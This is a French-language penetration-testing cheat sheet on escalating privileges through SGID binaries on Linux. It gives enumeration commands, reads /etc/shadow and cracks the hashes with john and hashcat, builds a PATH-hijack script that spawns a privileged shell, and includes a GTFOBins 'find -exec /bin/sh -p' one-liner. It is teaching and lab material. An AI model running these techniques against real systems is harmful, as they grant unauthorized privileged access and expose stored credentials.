# SGID (Set-Group-ID) — Linux PrivEsc

> Un binaire SGID s'exécute avec les **privilèges du groupe propriétaire**. Moins direct que SUID root, mais souvent suffisant pour lire des données sensibles (ex: groupe `shadow`) ou pivoter.

## 1. Énumération

```bash
# Trouver les SGID
find / -perm -2000 -type f 2>/dev/null
find / -perm -g=s -type f 2>/dev/null
find / -perm -2000 -type f -exec ls -la {} \; 2>/dev/null

# Comparer SUID+SGID
find / -perm -4000 -o -perm -2000 -type f 2>/dev/null
```

À surveiller :
- SGID sur groupes sensibles : `shadow`, `adm`, `mail`, `docker`, `lxd`, `disk`, `staff`
- Binaires custom SGID dans `/opt`, `/usr/local/bin`
- Outils standards en SGID (vérifier GTFOBins avec `+suid`/contexte groupe)

## 2. Schéma

```
Binaire SGID (owner: root, group: <groupe>)
        │
        ├─ groupe "shadow" ──> lecture /etc/shadow / hashes ──> crack -> root
        ├─ groupe "adm" ─────> lecture logs (/var/log) ────────> creds/tokens
        ├─ groupe "mail" ────> lecture mails ──────────────────> creds
        ├─ groupe "docker/lxd/disk" ──> (souvent via membership, mais SGID aussi)
        └─ binaire custom SGID ──> même logique que SUID (PATH hijack, SO hijack, RCE)
```

## 3. Différence SUID vs SGID

| | SUID | SGID |
|---|---|---|
| Bit | `u+s` (4000) | `g+s` (2000) |
| ls | `-rwsr-xr-x` | `-rwxr-sr-x` |
| Privilège obtenu | UID du propriétaire | GID du groupe |
| Cible typique | root shell | accès données/groupe privilégié |

## 4. Cas A — SGID `shadow` / lecture de hashes

Exemple :
```bash
$ find / -perm -2000 -type f -exec ls -la {} \; 2>/dev/null
-rwxr-sr-x 1 root shadow  ... /usr/bin/expiry
```

Un binaire SGID `shadow` peut permettre de lire `/etc/shadow` (selon le binaire). Plus directement, si un outil custom SGID shadow lit des fichiers :

```bash
# Si un binaire SGID permet lecture
/usr/local/bin/sgid-reader /etc/shadow
```

Si tu obtiens les hashes :
```bash
# extraire le hash root
grep '^root:' /etc/shadow > /tmp/root.hash
# crack (sha512crypt = $6$)
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/root.hash
# ou hashcat
hashcat -m 1800 /tmp/root.hash /usr/share/wordlists/rockyou.txt
```

## 5. Cas B — SGID custom (même attaques que SUID)

L'exploitation technique est identique à SUID : PATH hijack, shared object hijack, commande relative, injection d'arguments.

### Exemple : binaire SGID appelle `id` sans chemin absolu
```bash
$ ls -la /usr/local/bin/monitor
-rwxr-sr-x 1 root staff  15984 ... /usr/local/bin/monitor
$ strings /usr/local/bin/monitor | grep -E "system|exec|/bin"
system("id; whoami; ps aux")
```

Exploitation (pour obtenir le groupe `staff` / ou pivot si groupe utile) :
```bash
cd /tmp
cat > id << 'SH'
#!/bin/bash
/bin/bash -p
SH
chmod +x id
export PATH=/tmp:$PATH
/usr/local/bin/monitor
# shell avec le GID effectif du groupe du binaire
```

> Selon le contexte, un shell avec un GID privilégié peut suffire (lire logs, lire DB, écrire dans un dossier de déploiement). Pour root, il faut enchaîner.

## 6. Cas C — SGID + écriture dans des emplacements de groupe

Exemple : binaire/script exécuté par root fait confiance à des fichiers modifiables par un groupe dont tu as hérité via SGID.

```
Toi -> exécutes binaire SGID "staff" -> obtiens droits d'écriture sur /opt/app/
        -> /opt/app/deploy.sh est exécuté par root via cron
        -> injection => root
```

C'est un pattern de **pivot** : SGID ne donne pas root directement, mais donne l'accès nécessaire à la prochaine étape.

## 7. Cas D — Abus via GTFOBins (contexte groupe)

Certains binaires GTFOBins fonctionnent aussi en SGID (même mécanique `-p`/egid) :
```bash
# Si find est SGID sur un groupe intéressant
find . -exec /bin/sh -p \; -quit
# Le shell aura l'egid du groupe. Vérifier:
id
```

Vérifier la page GTFOBins du binaire (section SUID couvre souvent le comportement euid/egid).

## 8. Exemple réel / plateformes

- **THM Linux PrivEsc** : inclut des scénarios SUID/SGID.
- **PG Practice / HTB** : SGID custom moins fréquent que SUID, mais le pattern "binaire custom + commande relative" est identique.
- **Pentest réel** : SGID `adm` sur un binaire qui lit logs, ou SGID sur outil de backup exposant des fichiers sensibles.

## 9. Checklist

```text
[ ] find / -perm -2000 -type f 2>/dev/null
[ ] Identifier les groupes propriétaires (shadow, adm, disk, mail, custom)
[ ] Binaire standard ? -> GTFOBins
[ ] Binaire custom ? -> strings/ltrace/strace
[ ] Le groupe obtenu donne-t-il accès à des fichiers sensibles ?
[ ] Peut-on pivoter (écriture dans dossier exécuté par root) ?
```

## Références
- https://gtfobins.github.io/
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#groups
